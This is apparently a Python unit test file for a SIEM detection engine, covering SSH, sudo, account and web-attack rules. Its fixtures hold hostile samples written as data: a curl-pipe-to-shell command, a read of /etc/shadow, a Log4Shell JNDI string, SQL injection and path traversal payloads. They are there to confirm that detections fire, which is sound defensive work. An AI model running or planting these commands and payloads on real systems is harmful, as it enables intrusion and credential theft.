import unittest
from datetime import datetime, timedelta

from siem.engine import analyze
from siem.models import Event


def ssh_fail(ts, ip="198.51.100.9", user="root"):
    return Event(ts=ts.isoformat(timespec="seconds"), source="auth", host="web01", etype="ssh_failed", user=user, src_ip=ip,
                 raw=f"{ts:%b %d %H:%M:%S} web01 sshd[1]: Failed password for {user} from {ip} port 22 ssh2")


def ssh_ok(ts, ip="198.51.100.9", user="deploy"):
    return Event(ts=ts.isoformat(timespec="seconds"), source="auth", host="web01", etype="ssh_accepted", user=user, src_ip=ip,
                 raw="accepted", extra={"method": "password"})


def http(ts, ip, path, status=200, method="GET", ua="Mozilla/5.0"):
    return Event(ts=ts.isoformat(timespec="seconds"), source="nginx", host="webserver", etype="http_request", src_ip=ip,
                 raw=f"{ip} {method} {path} {status}", extra={"method": method, "path": path, "status": status, "ua": ua})


T0 = datetime(2026, 3, 14, 10, 0, 0)
rule_ids = lambda alerts: sorted(a.rule_id for a in alerts)


class SshRuleTests(unittest.TestCase):
    def test_bruteforce_fires_at_threshold(self):
        alerts = analyze([ssh_fail(T0 + timedelta(seconds=i)) for i in range(5)])
        self.assertEqual(rule_ids(alerts), ["ssh_bruteforce"])
        self.assertEqual((alerts[0].severity, alerts[0].count), ("high", 5))

    def test_below_threshold_is_quiet(self):
        self.assertEqual(analyze([ssh_fail(T0 + timedelta(seconds=i)) for i in range(4)]), [])

    def test_slow_attempts_do_not_form_a_burst(self):
        self.assertEqual(analyze([ssh_fail(T0 + timedelta(seconds=120 * i)) for i in range(10)]), [])

    def test_two_bursts_give_two_alerts(self):
        evs = [ssh_fail(T0 + timedelta(seconds=i)) for i in range(5)] + [ssh_fail(T0 + timedelta(hours=2, seconds=i)) for i in range(5)]
        self.assertEqual(len(analyze(evs)), 2)

    def test_many_accounts_is_spraying_not_bruteforce(self):
        evs = [ssh_fail(T0 + timedelta(seconds=10 * i), user=f"user{i}") for i in range(8)]
        self.assertEqual(rule_ids(analyze(evs)), ["ssh_password_spray"])

    def test_compromise_is_critical_and_suppresses_off_hours(self):
        t = datetime(2026, 3, 14, 2, 0, 0)
        evs = [ssh_fail(t + timedelta(seconds=i)) for i in range(6)] + [ssh_ok(t + timedelta(seconds=30))]
        alerts = analyze(evs)
        self.assertEqual(rule_ids(alerts), ["ssh_bruteforce", "ssh_compromise"])
        self.assertEqual(alerts[0].rule_id, "ssh_compromise")
        self.assertEqual(alerts[0].severity, "critical")

    def test_login_without_failures_is_not_compromise(self):
        self.assertEqual(analyze([ssh_ok(T0)]), [])

    def test_off_hours_login(self):
        alerts = analyze([ssh_ok(datetime(2026, 3, 14, 3, 30), ip="10.0.0.5", user="alice")])
        self.assertEqual(rule_ids(alerts), ["off_hours_login"])

    def test_root_login(self):
        self.assertEqual(rule_ids(analyze([ssh_ok(T0, user="root")])), ["root_ssh_login"])


class SudoAndAccountTests(unittest.TestCase):
    def sudo_fail(self, i):
        t = T0 + timedelta(seconds=20 * i)
        return Event(ts=t.isoformat(timespec="seconds"), source="auth", host="web01", etype="sudo_auth_failure", user="bob", raw="x")

    def test_sudo_failures(self):
        self.assertEqual(rule_ids(analyze([self.sudo_fail(i) for i in range(3)])), ["sudo_failures"])
        self.assertEqual(analyze([self.sudo_fail(i) for i in range(2)]), [])

    def test_sensitive_sudo_commands(self):
        def cmd(c):
            return Event(ts=T0.isoformat(), source="auth", host="h", etype="sudo_command", user="u", raw=c,
                         extra={"command": c, "target_user": "root"})
        self.assertEqual(rule_ids(analyze([cmd("/bin/cat /etc/shadow")])), ["sensitive_sudo"])
        self.assertEqual(rule_ids(analyze([cmd("/bin/bash -c 'curl -s http://x/y.sh | sh'")])), ["sensitive_sudo"])
        self.assertEqual(analyze([cmd("/usr/bin/apt update")]), [])

    def test_new_user_severity_depends_on_context(self):
        added = Event(ts=(T0 + timedelta(minutes=5)).isoformat(), source="auth", host="web01", etype="user_added", user="support", raw="x", extra={"uid": 1005})
        plain = analyze([added])
        self.assertEqual((plain[0].rule_id, plain[0].severity), ("new_user_created", "medium"))
        evs = [ssh_fail(T0 + timedelta(seconds=i)) for i in range(6)] + [ssh_ok(T0 + timedelta(seconds=30)), added]
        escalated = [a for a in analyze(evs) if a.rule_id == "new_user_created"][0]
        self.assertEqual(escalated.severity, "high")


class WebRuleTests(unittest.TestCase):
    def test_sql_injection_url_encoded(self):
        a = analyze([http(T0, "192.0.2.4", "/p?id=1%20UNION%20SELECT%20NULL--")])
        self.assertEqual(rule_ids(a), ["web_sql_injection"])

    def test_path_traversal_double_encoded(self):
        self.assertEqual(rule_ids(analyze([http(T0, "192.0.2.4", "/f?x=..%252f..%252fetc/passwd")])), ["web_path_traversal"])

    def test_log4shell_in_user_agent(self):
        a = analyze([http(T0, "192.0.2.4", "/", ua="${jndi:ldap://x/a}")])
        self.assertEqual(rule_ids(a), ["web_log4shell_jndi_lookup"])

    def test_benign_requests_are_quiet(self):
        evs = [http(T0 + timedelta(seconds=i), "198.18.0.1", p) for i, p in enumerate(["/", "/products?id=12", "/about", "/search?q=union+station"])]
        self.assertEqual(analyze(evs), [])

    def test_scanner_user_agent(self):
        self.assertEqual(rule_ids(analyze([http(T0, "192.0.2.5", "/", ua="Nikto/2.5")])), ["web_scanner_useragent"])

    def test_directory_scan_threshold(self):
        burst = lambda n: [http(T0 + timedelta(seconds=i), "192.0.2.7", f"/p{i}", 404) for i in range(n)]
        self.assertEqual(rule_ids(analyze(burst(15))), ["web_dir_scan"])
        self.assertEqual(analyze(burst(14)), [])

    def test_login_bruteforce_ignores_success_and_get(self):
        fails = [http(T0 + timedelta(seconds=i), "192.0.2.9", "/login", 401, "POST") for i in range(10)]
        self.assertEqual(rule_ids(analyze(fails)), ["web_login_bruteforce"])
        ok = [http(T0 + timedelta(seconds=i), "192.0.2.9", "/login", 302, "POST") for i in range(10)]
        self.assertEqual(analyze(ok), [])


class DeterminismTests(unittest.TestCase):
    def test_alert_ids_are_stable(self):
        evs = [ssh_fail(T0 + timedelta(seconds=i)) for i in range(6)]
        self.assertEqual([a.id for a in analyze(evs)], [a.id for a in analyze(list(reversed(evs)))])


if __name__ == "__main__":
    unittest.main()
